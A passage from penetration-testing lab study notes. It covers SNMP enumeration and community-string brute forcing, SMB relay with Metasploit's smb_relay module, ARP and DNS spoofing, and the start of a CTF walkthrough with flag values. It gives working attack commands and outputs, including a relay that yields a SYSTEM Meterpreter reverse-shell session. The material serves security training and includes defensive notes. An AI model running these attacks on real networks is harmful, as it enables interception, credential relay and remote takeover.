- Forgetting the trailing `.0` on a scalar OID. Fix: `snmpget` needs the
  instance. `snmpwalk` does not.
- Using TCP. Fix: SNMP is UDP. Add `-sU` in Nmap and let snmpwalk use its
  default.
- Assuming `public` is read-only everywhere. Fix: some devices allow
  writes with `private`. Test with `snmpset` only in a lab.
- Ignoring v3. Fix: if v1 and v2c are refused, try
  `snmpwalk -v3 -l authNoPriv -u <user> -a SHA -A <pass> <host>`.

**Worked example.** You scan UDP 161, find it open, and run
`snmpget` with `public`. The reply gives the Windows build. You then walk
the tree and find the interface list and the running processes. That is
enough to plan the next step without touching a login prompt.

**Lab question angle:** "Which port and transport does SNMP use?" Answer:
UDP 161 for queries, UDP 162 for traps. "What is a community string?"
Answer: the plain text password SNMPv1 and v2c use for authentication.

**Why it works and how defenders stop it:** SNMP was designed for trusted
management networks and shipped with default strings. Defenders move to
SNMPv3, change the strings, and block UDP 161 at the perimeter.

**Memory aid:** 161 asks, 162 tells. The community string is the password.

### 3.14 SNMP Enumeration

**In one line:** You find UDP 161, guess the community string, and then
walk the MIB to read users, interfaces, software, and uptime.

**Theory in simple words.** SNMP enumeration is querying SNMP-enabled
devices for information that helps you plan an attack. The notes list six
outcomes:

- Identify which devices have SNMP enabled.
- Extract system information: names, operating systems, versions.
- Identify community strings, including default and weak ones.
- Retrieve network configuration: routes, interfaces, IP addresses.
- Collect user and group information.
- Identify services and applications.

The tool chain is short. Nmap finds the port and can brute force the
string. `snmpwalk` reads the tree. `snmpget` reads one value. The Nmap
`snmp-*` scripts do the same job in one run and print a summary.

Analogy: SNMP is a filing cabinet with no lock on the drawer. The
community string is the label on the drawer. Once you guess the label, you
can read every folder inside.

**How it works:**

1. Scan UDP 161 to find SNMP agents.
2. Brute force or guess the community string.
3. Walk the MIB from the root, or from a branch you care about.
4. Read the values: interfaces, users, processes, installed software.
5. Save the output to a file so you can grep it.
6. Use the names and versions to pick the next attack.

**Hands-on: find it, guess it, walk it.**

Command 1, find the port:

```bash
nmap -sU -p 161 demo.ine.local
```

Output:

```text
PORT      STATE SERVICE
161/udp   open  snmp
```

- `-sU` is required. SNMP is UDP, and a TCP scan will never see it.
- `open` here is reliable because the agent answered a probe.

Command 2, list the available scripts:

```bash
ls -al /usr/share/nmap/scripts/ | grep -e "snmp"
```

Output (12 rows, sizes and dates trimmed here for width):

```text
snmp-brute.nse
snmp-hh3c-logins.nse
snmp-info.nse
snmp-interfaces.nse
snmp-ios-config.nse
snmp-netstat.nse
snmp-processes.nse
snmp-sysdescr.nse
snmp-win32-services.nse
snmp-win32-shares.nse
snmp-win32-software.nse
snmp-win32-users.nse
```

How to read it: the names tell you what each script returns. `brute`
guesses the string, `win32-users` lists accounts, `interfaces` lists network
cards, `processes` lists running programs.

Command 3, brute force the string:

```bash
nmap -sU -p 161 --script=snmp-brute demo.ine.local
```

Output:

```text
PORT      STATE SERVICE
161/udp   open  snmp
| snmp-brute:
|   public - Valid credentials
|   private - Valid credentials
|_  secret - Valid credentials
```

How to read it:

- Three strings work: `public`, `private`, and `secret`.
- `public` is normally read-only. `private` is normally read-write. That
  difference matters if you plan to change a value.
- The script uses its own small wordlist. A real engagement would add a
  bigger one with `snmp-brute.communitiesdb`.

Command 4, walk the tree:

```bash
snmpwalk -v 1 -c public demo.ine.local
```

- `-v 1` is the SNMP version.
- `-c public` is the community string.
- With no OID, snmpwalk starts at the root and prints everything.

The notes capture ends before the output. The next command shows what a
full walk returns.

Command 5, run every SNMP script and save it:

```bash
nmap -sU -p 161 --script snmp-* demo.ine.local > snmpinfo
```

Output (the top is scrolled off in the notes; long lines are wrapped here):

```text
|   Status: up
|   Traffic stats: 369.59 Kb sent, 384.82 Kb received
|   AWS PV Network Device #0-QoS Packet Scheduler-0000\x00
|     MAC address: 0e:3e:da:38:42:d5 (Unknown)
|     Type: ethernetCsmacd Speed: 1 Gbps
|     Status: up
|   AWS PV Network Device #0-WFP 802.3 MAC Layer LightWeight
|   Filter-0000\x00
|     MAC address: 0e:3e:da:38:42:d5 (Unknown)
| snmp-win32-users:
|   Administrator
|   DefaultAccount
|   Guest
|   WDAGUtilityAccount
|   admin
| snmp-sysdescr: Hardware: Intel64 Family 6 Model 79 Stepping 1
|   AT/AT COMPATIBLE - Software: Windows Version 6.3
|   (Build 17763 Multiprocessor Free)
|_  System uptime: 8m52.49s (53249 timeticks)
```

How to read it:

- `snmp-interfaces` gives the network cards, their MAC addresses, speed,
  and traffic counters. The `\x00` is a null character in the device name.
- `snmp-win32-users` gives five accounts. `admin` is the custom one, and
  the same name appeared in the SMB enumeration in 3.7.
- `snmp-sysdescr` gives the hardware and the Windows build. Build 17763 is
  Windows Server 2019.
- `System uptime: 8m52.49s` tells you the host rebooted recently. A short
  uptime plus a fresh build is a lab or a patched host.
- `>` redirects the output to `snmpinfo`. You grep that file instead of
  re-running the scan.

**Useful variations:**

- Walk one branch: `snmpwalk -v1 -c public 10.4.25.28 .1.3.6.1.2.1.25`
- Grep the saved file: `grep -i "user\|share\|flag" snmpinfo`
- Try v2c: `snmpwalk -v2c -c public 10.4.25.28`
- Use a bigger community list:
  `nmap -sU -p161 --script snmp-brute --script-args
  snmp-brute.communitiesdb=communities.txt <host>`

**Common mistakes and fixes:**

- Scanning TCP 161. Fix: use `-sU`. A TCP scan reports the port closed.
- Forgetting that `snmpwalk` needs a version and a string. Fix: the
  minimum is `-v1 -c public`.
- Reading a truncated walk as the whole tree. Fix: save to a file and
  count the lines. A full walk of a Windows host is thousands of lines.
- Assuming `public` gives write access. Fix: test with `snmpget` first,
  and only try `snmpset` in a lab you own.

**Worked example.** You scan UDP 161, find it open, and run `snmp-brute`.
`public`, `private`, and `secret` all work. You run the full script set,
save it to `snmpinfo`, and grep for users. Five accounts appear, including
`admin`. You now have a username list for the SMB attack in 3.7.

**Lab question angle:** "Which Nmap script brute forces SNMP community
strings?" Answer: `snmp-brute`. "Which script lists Windows accounts over
SNMP?" Answer: `snmp-win32-users`.

**Why it works and how defenders stop it:** SNMPv1 and v2c send the
community string in clear text, and default strings are common. Defenders
use SNMPv3, change the strings, and restrict UDP 161 to management hosts.

**Memory aid:** Find 161, guess the string, walk the tree, grep the file.

### 3.15 SMB Relay: The Theory

**In one line:** An SMB relay captures a live NTLM authentication and
forwards it to another server, so the attacker logs in without ever
knowing the password.

**Theory in simple words.** SMB relay is a network attack. The attacker
sits between a client and a server, intercepts the SMB authentication,
and relays it to a different server that trusts the same credentials. The
notes break it into four steps:

- Interception: get a man-in-the-middle position, by ARP spoofing, DNS
  poisoning, or a rogue SMB server.
- Capturing authentication: when the client connects, it sends NTLM
  authentication data, including the NTLM hash.
- Relaying: instead of cracking the hash, forward it to another server.
- Gain access: if the relay succeeds, you have the user's access on that
  server, which can mean files, databases, or admin rights.

The key difference from pass-the-hash: pass-the-hash needs the hash value
so you can use it later. A relay never needs the value. It forwards the
live authentication while the client is still talking.

Why it works: NTLM challenge-response proves the client knows the
password, but it does not bind that proof to a specific server. If SMB
signing is off, the second server accepts the forwarded proof.

Analogy: a courier shows a signed letter of authority at building A. You
copy the signature and show it at building B, which accepts the same
signature. You never learned how to forge it.

**How it works:**

1. The victim resolves a name, for example `fileserver.sportsfoo.com`.
2. DNS or ARP poisoning points that name at the attacker.
3. The victim opens SMB to the attacker and starts NTLM authentication.
4. The attacker forwards the NTLM negotiate and challenge to the real
   target.
5. The victim answers the challenge. The attacker forwards the answer.
6. The target accepts it and the attacker has a session as the victim.

**Hands-on: read the module's own transcript.**

The notes capture the relay in action. The lines below are the module's
output, shown here so you can read the sequence before you build it in
3.16.

```text
[*] Sending NTLMSSP NEGOTIATE to 172.16.5.10
[*] Extracting NTLMSSP CHALLENGE from 172.16.5.10
[*] Forwarding the NTLMSSP CHALLENGE to 172.16.5.5:49164
[*] Extracting the NTLMSSP AUTH resolution from 172.16.5.5:49164
[*] Forwarding the NTLMSSP AUTH resolution to 172.16.5.10
[+] SMB auth relay against 172.16.5.10 succeeded
```

How to read it:

- `NEGOTIATE` is the first SMB message. The attacker opens it with the
  target, 172.16.5.10.
- `CHALLENGE` is the random value the target sends. The attacker passes it
  to the victim, 172.16.5.5.
- `AUTH resolution` is the victim's answer to the challenge. The attacker
  forwards it to the target.
- `succeeded` means the target accepted the answer. The session is now the
  victim's.

**Useful variations:**

- Responder instead of a relay: capture the hash and crack it offline.
  That is a different attack with a different tool.
- Relay to LDAP or HTTP instead of SMB: same idea, different protocol.
- Force authentication: send a file with a UNC path, or poison a name the
  victim will resolve.

**Common mistakes and fixes:**

- Relaying to the same host the victim connected to. Fix: relay to a
  different host. The target must not be the victim's own machine.
- Forgetting that SMB signing blocks the relay. Fix: check
  `smb-security-mode` first. Signing must be off on the target.
- Expecting a relay from a guest session. Fix: guest has no NTLM material
  worth relaying. You need a real user authentication.
- Relaying a machine account to a domain controller. Fix: that is blocked
  by default. Relay a user account to a member server.

**Worked example.** A Windows 7 client at 172.16.5.5 opens the share
`\\fileserver.sportsfoo.com`. DNS poisoning points the name at your Kali
box. The client authenticates to you, you forward the exchange to
172.16.5.10, and the target accepts. You get a Meterpreter session as
`NT AUTHORITY\SYSTEM` on the file server.

**Lab question angle:** "What does an SMB relay need to succeed?" Answer:
a captured NTLM authentication, a target that accepts it, and SMB signing
disabled. "How is it different from pass-the-hash?" Answer: a relay
forwards the live authentication and never needs the hash value.

**Why it works and how defenders stop it:** NTLM does not bind the
authentication to one server. Defenders enable SMB signing, disable NTLM
where possible, and use Kerberos.

**Memory aid:** Intercept, capture, relay, access. Four steps, no password.

### 3.16 SMB Relay: Module Setup

**In one line:** `exploit/windows/smb/smb_relay` needs three addresses:
where it listens, where the payload calls back, and which host to relay to.

**Theory in simple words.** The Metasploit module is a rogue SMB server.
It accepts the victim's authentication, forwards it to `SMBHOST`, and when
the target accepts, it runs a payload on the target. The payload is a
normal Meterpreter reverse TCP, so it needs `LHOST` and `LPORT`.

Three addresses, three jobs:

- `SRVHOST`: the address the rogue SMB server listens on. It must be the
  address the victim will connect to.
- `LHOST`: the address the payload connects back to. Usually the same as
  `SRVHOST`.
- `SMBHOST`: the relay target. The host that will accept the forwarded
  authentication.

The notes set all three to the lab addresses: attacker 172.16.5.101,
target 172.16.5.10. The victim is 172.16.5.5.

Analogy: you are a forwarding desk. `SRVHOST` is your desk address,
`SMBHOST` is the office you forward to, and `LHOST` is where you want the
reply sent.

**How it works:**

1. The module starts a rogue SMB server on `SRVHOST:445`.
2. The victim connects and starts NTLM authentication.
3. The module relays the exchange to `SMBHOST:445`.
4. The target accepts and the module has an authenticated SMB session.
5. The module uploads and runs the payload on the target.
6. The payload connects back to `LHOST:LPORT`.

**Hands-on: configure the module.**

Command 1, look at the options:

```bash
use exploit/windows/smb/smb_relay
show options
```

Output (the long description is wrapped here for width):

```text
   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique
   LHOST     192.168.0.3      yes       The listen address
   LPORT     4444             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

How to read it:

- `LHOST 192.168.0.3` is the module default, not the lab address. You must
  change it. The notes make this point in their corrections.
- `LPORT 4444` is the callback port. Leave it unless it is taken.
- `EXITFUNC thread` controls how the payload exits. Leave the default.
- `Automatic` is the only target. The module picks the payload for the
  target it relays to.

Command 2, set the three addresses:

```bash
set SRVHOST 172.16.5.101
set LHOST 172.16.5.101
set SMBHOST 172.16.5.10
```

Output:

```text
SRVHOST => 172.16.5.101
LHOST => 172.16.5.101
SMBHOST => 172.16.5.10
```

- `SRVHOST` is the attacker's IP. The victim must be able to reach it.
- `LHOST` is the same address, because the payload calls back to the
  attacker.
- `SMBHOST` is the file server. It must accept the victim's credentials
  and have signing off.

The lab layout from the notes:

```text
+------------------+         +------------------+
| Client           |         | Default Gateway  |
| 172.16.5.5       |         | 172.16.5.1       |
+--------+---------+         +--------+---------+
         |                            |
         |   Network 172.16.5.0/24    |
         +--------------+-------------+
                        |
+------------------+    |    +------------------+
| Attacker         |----+----| Target           |
| 172.16.5.101     |         | 172.16.5.10      |
+------------------+         +--------+---------+
                                      |
                          Network 10.10.10.0/24
                                      |
                     +----------------+----------------+
                     |                                 |
            ftp.sportsfoo.com                intranet.sportsfoo.com
               10.10.10.6                        10.10.10.10
```

How to read it:

- The client and the target are on 172.16.5.0/24. The attacker is on the
  same subnet, which is what makes ARP spoofing possible.
- The target also has a leg on 10.10.10.0/24, where the FTP and intranet
  servers live. That is the next pivot.
- `fileserver.sportsfoo.com` is the name the client resolves. Poisoning
  that name is the first half of the attack.

Command 3, start it:

```bash
exploit
```

Output:

```text
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.
[*] Started reverse TCP handler on 172.16.5.101:4444
[*] Started service listener on 172.16.5.101:445
[*] Server started.
```

How to read it:

- `Exploit completed, but no session was created` is normal. The module is
  a listener. It waits for a victim.
- `Started service listener on 172.16.5.101:445` means the rogue SMB
  server is up.
- `Started reverse TCP handler` means the payload handler is ready.

**Useful variations:**

- Check the job list: `jobs`
- Stop the listener: `jobs -k 0`
- Change the payload:
  `set PAYLOAD windows/meterpreter/reverse_tcp`
- Relay to several hosts: run one module per `SMBHOST`, each on its own
  `SRVHOST` interface.

**Common mistakes and fixes:**

- Leaving `LHOST` at 192.168.0.3. Fix: set it to the lab interface. The
  default is a placeholder.
- Setting `SMBHOST` to the victim. Fix: the relay target must be a
  different host.
- Starting the module before the poisoning. Fix: order does not matter for
  the listener, but the victim must be poisoned before it connects.
- Port 445 already in use. Fix: stop Samba on Kali with
  `systemctl stop smbd`, or use a different `SRVHOST`.

**Worked example.** You set `SRVHOST` and `LHOST` to 172.16.5.101 and
`SMBHOST` to 172.16.5.10. You run `exploit` and see the listener start.
You then poison DNS and ARP in 3.17. When the victim opens the file
server, the module relays the authentication and a session appears.

**Lab question angle:** "Which option names the relay target?" Answer:
`SMBHOST`. "Which option does the payload call back to?" Answer: `LHOST`.

**Why it works and how defenders stop it:** the module is a normal SMB
server from the victim's point of view. Defenders enable signing, disable
LLMNR and NBT-NS, and monitor for unexpected SMB servers on the LAN.

**Memory aid:** SRVHOST listens, SMBHOST receives, LHOST calls back.

### 3.17 ARP and DNS Spoofing for the Relay

**In one line:** ARP spoofing puts your machine in the path, and DNS
spoofing makes the victim resolve the file server to your address.

**Theory in simple words.** Two separate lies make the relay work.

ARP spoofing is a layer 2 attack. ARP maps an IP address to a MAC address
inside one subnet, and it has no authentication. You send fake ARP replies
that say "172.16.5.1 is at my MAC". The victim updates its ARP cache and
sends gateway traffic to you. You do the same to the gateway, telling it
that the victim's IP is at your MAC. Now both directions pass through you.

DNS spoofing is a layer 7 attack. When the victim asks "what is the address
of fileserver.sportsfoo.com", you answer first with your own address.
dnsspoof watches UDP port 53 and replies to matching names.

You also need IP forwarding. Without it, the victim's traffic reaches you
and stops. With it, your kernel forwards packets between the two
interfaces, so the victim's normal traffic still works and nobody notices.

Analogy: ARP spoofing is redirecting the mail so it comes to your house.
DNS spoofing is changing the address book so the victim writes your
address on the envelope. IP forwarding is you actually re-posting the
letters you do not care about.

**How it works:**

1. Enable IP forwarding so traffic can pass through.
2. Start dnsspoof with a file that maps `*.sportsfoo.com` to your IP.
3. Poison the victim's ARP entry for the gateway.
4. Poison the gateway's ARP entry for the victim.
5. The victim resolves the file server to your IP and connects to you.
6. The relay module forwards the authentication to the real target.

**Hands-on: build the man in the middle.**

Command 1, the fake DNS record:

```bash
echo "172.16.5.101 *.sportsfoo.com" > dns
```

- `echo` writes one line to a file named `dns`.
- `172.16.5.101` is the attacker.
- `*.sportsfoo.com` is a wildcard. Every subdomain resolves to the
  attacker, including `fileserver` and `ftp`.

Command 2, start dnsspoof:

```bash
dnsspoof -i eth1 -f dns
```

Output:

```text
dnsspoof: listening on eth1 [udp dst port 53 and not src 172.16.5.101]
```

- `-i eth1` is the interface on the victim's subnet.
- `-f dns` is the file with the fake records.
- The filter line tells you it answers DNS queries that are not from
  itself.

Command 3, enable forwarding:

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

- `/proc/sys/net/ipv4/ip_forward` is the kernel switch for routing between
  interfaces.
- `1` means on. `0` means off.
- This change lasts until reboot. That is fine for a lab.

Command 4, poison the victim:

```bash
arpspoof -i eth1 -t 172.16.5.5 172.16.5.1
```

Output (wrapped here for width):

```text
8:0:27:d4:ee:5d 8:0:27:8f:79:cc 0806 42: arp reply 172.16.5.1
is-at 8:0:27:d4:ee:5d
```

- `-t 172.16.5.5` is the target to convince.
- `172.16.5.1` is the address being spoofed. The command reads as: tell
  the victim that the gateway is at my MAC.
- The output line is the ARP reply being sent, over and over.

Command 5, poison the gateway, in a second terminal:

```bash
arpspoof -i eth1 -t 172.16.5.1 172.16.5.5
```

Output (wrapped here for width):

```text
8:0:27:d4:ee:5d 8:0:27:8f:79:cc 0806 42: arp reply 172.16.5.5
is-at 8:0:27:d4:ee:5d
```

- Now the gateway believes the victim is at your MAC.
- Both directions pass through you, which is what a full man in the middle
  needs.

Command 6, start the relay:

```bash
exploit
jobs
```

Output:

```text
[*] Exploit running as background job 0.
[*] Started reverse TCP handler on 172.16.5.101:4444
[*] Started service listener on 172.16.5.101:445
[*] Server started.

Jobs
====

  Id  Name                            Payload
  --  ----                            -------
  0   Exploit: windows/smb/smb_relay  windows/meterpreter/reverse_tcp
```

- The module is a listener. It waits for the victim to authenticate.
- `jobs` confirms the listener and the payload.

Command 7, the session:

```bash
sessions
```

Output (wrapped here for width):

```text
  Id  Name         Type         Information
  --  ----         ----         -----------
  1   meterpreter  x86/windows  NT AUTHORITY\SYSTEM @ FILESERVER
      Connection: 172.16.5.101:4444 -> 172.16.5.10:49158
```

- `NT AUTHORITY\SYSTEM @ FILESERVER` is the result. The relayed
  authentication gave SYSTEM on the target.
- The connection line shows the callback from the target to the attacker.

**Useful variations:**

- Poison one direction only: run just the victim command. Traffic goes
  out through you but replies take the normal path. That is enough for
  DNS spoofing.
- Restore the ARP tables when done: stop arpspoof and wait, or run
  `arp -d` on the victim.
- Use ettercap instead of two arpspoof processes: it does both directions
  in one tool.
- Poison a whole subnet: `arpspoof -i eth1 172.16.5.1` without `-t` sends
  to every host.

**Common mistakes and fixes:**

- Forgetting IP forwarding. Fix: the victim loses connectivity and the
  user notices. Run the `echo 1` command first.
- Running both arpspoof commands in one terminal. Fix: each one blocks.
  Use two terminals or add `&`.
- Using the wrong interface. Fix: `ip a` and pick the one on the victim's
  subnet.
- Expecting the relay without DNS spoofing. Fix: the victim must resolve
  the file server to you. ARP alone only puts you in the path.

**Worked example.** You enable forwarding, start dnsspoof with
`*.sportsfoo.com`, and poison both directions. The victim opens the file
server, resolves it to 172.16.5.101, and authenticates to your rogue SMB
server. The module relays to 172.16.5.10 and a SYSTEM session appears.
You now have a foothold on the internal file server.

**Lab question angle:** "Which two attacks combine to make an SMB relay
work?" Answer: ARP spoofing to get in the path, and DNS spoofing to
redirect the name. "Why enable IP forwarding?" Answer: so the victim's
other traffic still passes and the attack stays unnoticed.

**Why it works and how defenders stop it:** ARP and DNS have no
authentication. Defenders use dynamic ARP inspection, DHCP snooping,
DNSSEC, and static ARP entries on critical hosts.

**Memory aid:** Forward, spoof DNS, poison both ways, relay.

### 3.18 CTF 1: The Six Tasks

**In one line:** The lab ends with a six-flag challenge that chains every
technique in the module into one path.

**Theory in simple words.** A capture the flag exercise gives you a target
and a set of goals. Each goal has a token hidden somewhere on the target.
You find it, submit it, and move to the next. The six tasks in this lab
are written as hints, not commands. Your job is to translate each hint
into a technique from this module.

The target is `target1.ine.local`, a Linux host with Samba, SSH, and SNMP.
Behind it is `target2.ine.local`, a file server you cannot reach directly.
The chain is: diagnostic port, SNMP, null session, credentialed share,
SSH tunnel, final share.

Analogy: a six-room escape room. Each room's clue is written in the
language of the previous room's tool.

**How it works:** the six tasks and the technique each one needs.

| Task | Hint in plain words | Technique |
|------|---------------------|-----------|
| 1 | Service wants a low source port | nc -p 53 |
| 2 | Management layer, not defaults | SNMP community string |
| 3 | File service, no credentials | smbclient -N |
| 4 | One share needs an account | svc_backup credential |
| 5 | Second server, trusts the first | SSH tunnel |
| 6 | Database share, credentials nearby | db_admin from README |

**Hands-on: plan before you touch the keyboard.**

Write this list in your notes before you start:

1. Full TCP scan of `target1.ine.local`.
2. Read the odd port's banner. Try a low source port.
3. Scan UDP 161, then guess the community string.
4. Walk SNMP and grep for `flag`, `account`, `token`.
5. List SMB shares with no credentials.
6. Read the public share.
7. Use the account from SNMP on the restricted share.
8. Read the notes there for the next host.
9. SSH to the first host and look for a tunnel path.
10. Tunnel SMB to the second host and read its guest share.
11. Use the credentials in that share on the last share.

**Useful variations:**

- If a flag is a file path, read the file. If it is a value, copy it
  exactly.
- Keep every token in one file with the task number. Six flags are easy to
  mix up.
- If a share name is hidden, try the common ones: `public`, `backup`,
  `dropbox`, `sql-backups`, `Documents`, `K$`.

**Common mistakes and fixes:**

- Skipping the odd port because it is not a known service. Fix: unknown
  ports are where the custom service lives.
- Guessing SNMP strings at random. Fix: try `public`, `private`,
  `secret`, then the company name in lower case.
- Forgetting `-N` on smbclient. Fix: without it, smbclient prompts for a
  password and the null session never happens.
- Trying to reach the second host directly. Fix: it only accepts
  connections from the first host. Tunnel through it.

**Worked example.** You scan, find 13337, connect from source port 53, and
get Flag1. The banner says SNMP is enabled. You walk SNMP with the
community string `mngt`, find Flag2 and the account `svc_backup`. You list
shares anonymously, read the public notice for Flag3, then log in as
`svc_backup` for Flag4. The notes point at `target2`. You tunnel SMB over
SSH, read the dropbox for Flag5 and the database password, then read the
last share for Flag6.

**Lab question angle:** "What is the first step in a CTF chain?" Answer:
a full port scan, including high ports. "Why keep a token file?" Answer:
six flags are easy to confuse, and the exam asks for exact values.

**Why it works and how defenders stop it:** each step leaks a little more
than the last. Defenders break the chain at any link: no diagnostic port,
no default community string, no anonymous share, no reusable credential.

**Memory aid:** Port, SNMP, null, credential, tunnel, database.

### 3.19 CTF: The Perimeter Scan and Flag 1

**In one line:** A full TCP scan finds an unknown port on 13337, and the
service only answers connections that come from a low source port.

**Theory in simple words.** The first task says an ordinary scan reveals
little, and a diagnostic service only responds to connections that look
like well-known traffic. That is a source port filter. Many services and
firewalls treat a connection from source port 53 as DNS and allow it. The
service checks the source port and refuses anything else.

`nc` lets you choose the source port with `-p`. That is the whole trick.

Analogy: a club with a dress code. The service does not care who you are,
only that you arrive dressed as a DNS packet.

**How it works:**

1. Scan all TCP ports, not just the top 1000.
2. Find the unknown port and read its fingerprint.
3. Connect with `nc` from source port 53.
4. Read the banner and the token.

**Hands-on: scan and connect.**

Command 1, full scan:

```bash
nmap -A -Pn -p- target1.ine.local
```

Part by part:

- `-A` turns on OS detection, version detection, script scanning, and
  traceroute.
- `-Pn` skips discovery.
- `-p-` scans all 65535 TCP ports.

Output (long lines are wrapped here for width):

```text
Nmap scan report for target1.ine.local (192.206.245.3)
Host is up (0.000053s latency).
Not shown: 65530 closed tcp ports (reset)
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
                            (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 eb:f9:de:82:70:06:35:cc:d3:b5:6e:23:39:8c:60:f8
|       (ECDSA)
|_  256 [ED25519 fingerprint not legible in the capture]
139/tcp   open  netbios-ssn Samba smbd 3.X - 4.X
                            (workgroup: ASHCROFT)
199/tcp   open  smux        Linux SNMP multiplexer
445/tcp   open  netbios-ssn Samba smbd 4.19.5-Ubuntu
                            (workgroup: ASHCROFT)
13337/tcp open  unknown
| fingerprint-strings:
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, FourOhFourRequest,
|   GenericLines, GetRequest, HTTPOptions, Help, Kerberos, LPDString,
|   NULL, RPCCheck, RTSPRequest, SMBProgNeg, SSLSessionReq,
|   TLSSessionReq, TerminalServerCookie, X11Probe:
|_    NETDIAG: access denied (diagnostic channel expects mgmt
      source port)
```

How to read it:

- 22 is SSH, 139 and 445 are Samba, 199 is `smux`, and 13337 is unknown.
- The fingerprint block lists every probe that got the same answer:
  `access denied`. The service answers, but refuses the connection.
- The message names the reason: `expects mgmt source port`. That is the
  hint for the next command.
- The ED25519 fingerprint is not legible in the capture. The notes mark it
  rather than guess. The ECDSA one is readable.

Command 2, connect from port 53:

```bash
sudo nc -p 53 target1.ine.local 13337
```

Part by part:

- `sudo` is needed because binding a low port requires root.
- `-p 53` sets the source port to 53, the DNS port.
- `target1.ine.local` and `13337` are the host and port.

Output:

```text
ASHCROFT-LOGISTICS NETDIAG v2.1
link: UP mtu: 1500 mgmt: SNMP(v1) enabled on this host
diagnostic token: Flag1_8663feaffe58485e81d8a594588c2584
```

How to read it:

- `NETDIAG v2.1` is the service banner.
- `mgmt: SNMP(v1) enabled on this host` is the hint for task 2. The
  management layer is SNMP, and it is version 1.
- `diagnostic token:` is Flag1. Copy the whole value after the colon.

**Useful variations:**

- Try other low ports if 53 is refused: `-p 80`, `-p 123`, `-p 443`.
- Keep the connection open: add `-v` for verbose output.
- Use a one-liner that sends a newline: `printf '\n' | nc -p 53 host 13337`

**Common mistakes and fixes:**

- Scanning only the top 1000 ports. Fix: use `-p-`. Port 13337 is outside
  the default set.
- Running `nc` without sudo. Fix: binding port 53 needs root. You get
  `Permission denied` otherwise.
- Reading the fingerprint block as a failure. Fix: it is the service
  telling you what it wants.

**Worked example.** The full scan shows 13337 open with an access denied
fingerprint. You connect with `nc -p 53` and get the banner, the SNMP
hint, and Flag1. You write down: SNMP v1, community string unknown, next
step is a walk.

**Lab question angle:** "Why does the service refuse a normal connection?"
Answer: it filters on the source port and expects a low, well-known port.
"How do you set the source port in netcat?" Answer: `-p <port>`.

**Why it works and how defenders stop it:** source port filtering is a
weak access control, because the client chooses the source port. Defenders
use real authentication, not port numbers.

**Memory aid:** Unknown port, low source port, read the banner.

### 3.20 CTF: SNMP and Flag 2

**In one line:** The banner named SNMP, so you walk the tree with the
community string `mngt`, find a stored command output, and read the flag
from it.

**Theory in simple words.** The first task told you SNMP is enabled. The
second says the management layer will not answer the obvious defaults.
`public` fails, so you try something related to the company or the host.
The string here is `mngt`, short for management.

Once the string works, `snmpwalk` prints the whole tree. The interesting
part is Net-SNMP's extend table. It lets an administrator expose the
output of a shell command as an SNMP value. That is convenient for
monitoring and terrible for secrecy: the output can contain a file path
and the file's contents.

The OID tells you which command. `.1.3.6.1.4.1.8072` is Net-SNMP's
enterprise number. `.1.3.2` is the extend table. The last numbers are an
index: a length, then the ASCII codes of the command name. `4.100.105.97.103`
is length 4, then 100 105 97 103, which is `diag`.

Analogy: the extend table is a noticeboard where the building manager
pins the output of every check he runs. The index is the label on the
pinned page.

**How it works:**

1. Walk the tree with the working community string.
2. Grep the output for `flag`, `token`, or `account`.
3. Read the OID that holds a command path.
4. Query the matching output OID with `snmpget`.
5. Read the value.

**Hands-on: walk, grep, get.**

Command 1, the first attempt:

```bash
snmpwalk -v1 -c mngt target1.ine.local | grep -i flag2
```

Output (wrapped here for width):

```text
iso.3.6.1.4.1.8072.1.3.2.2.1.3.4.100.105.97.103 = STRING:
"/etc/snmp/...
```

How to read it:

- `-v1` and `-c mngt` are the version and the string that worked.
- The pipe sends the whole walk to `grep`, which keeps only lines with
  `flag2`.
- The value is cut off by the terminal width. It starts with
  `/etc/snmp/`, so the flag is in a file on the host.

Command 2, save the enterprise branch:

```bash
snmpwalk -v2c -c mngt target1.ine.local .1.3.6.1.4.1.8072 \
  > snmpwalk_enterprise.txt
```

- `-v2c` works too. The string is the same.
- `.1.3.6.1.4.1.8072` limits the walk to Net-SNMP's branch, which is much
  smaller than the whole tree.
- `>` saves it so you can grep without re-running the walk.

Command 3, grep the file:

```bash
grep flag2 snmpwalk_enterprise.txt
```

Output (wrapped here for width):

```text
iso.3.6.1.4.1.8072.1.3.2.2.1.3.4.100.105.97.103 = STRING:
"/etc/snmp/...
```

Command 4, look at the SNMP config folder on the host:

```bash
cd /etc/snmp/
ls -la
```

Output:

```text
total 24
drwxr-xr-x 1 root root       4096 Jun 26  2024 .
drwxr-xr-x 1 root root       4096 Nov 17 18:41 ..
-rw-r--r-- 1 root root        510 Aug 19  2023 snmp.conf
-rw-r----- 1 root Debian-snmp 3108 Aug 19  2023 snmpd.conf
drwxr-xr-x 2 root root       4096 Mar  7  2024 snmpd.conf.d
```

- `snmpd.conf` is mode `640`, owned by `root:Debian-snmp`. A normal user
  cannot read it.
- The listing does not show `.flag2`, even though the SNMP value names
  that path. `ls -la` should show a dot file, so the two captures do not
  agree. Treat the file as present on the host and flag the gap.

Command 5, read the value:

```bash
snmpget -v2c -c mngt target1.ine.local \
  .1.3.6.1.4.1.8072.1.3.2.3.1.2.4.100.105.97.103
```

Output (wrapped here for width):

```text
iso.3.6.1.4.1.8072.1.3.2.3.1.2.4.100.105.97.103 = STRING:
"Flag2_3e53295bdbba410ea88a8aec504e97af"
```

How to read it:

- `.1.3.6.1.4.1.8072.1.3.2.3.1.2` is `nsExtendOutput1Line`, the first line
  of the command's output.
- `4.100.105.97.103` is the index for `diag`.
- The value is Flag2.

Command 6, find the account hint:

```bash
snmpwalk -v1 -c mngt target1.ine.local .1 > snmp
grep account snmp
```

Output (wrapped here for width):

```text
iso.3.6.1.4.1.8072.1.3.2.2.1.3.10.98.97.99.107.117.112.110.111.
116.101 = STRING: "MAINT: nightly backup runs as service svc_backup
(SMB + SSH on this host). Rotate pw quarterly."
```

How to read it:

- The index `10.98.97.99.107.117.112.110.111.116.101` is length 10, then
  the ASCII codes for `backupnote`.
- The value names the account: `svc_backup`, used for SMB and SSH.
- That is the account for task 4.

Command 7, confirm the file path:

```bash
snmpwalk -v1 -c mngt target1.ine.local \
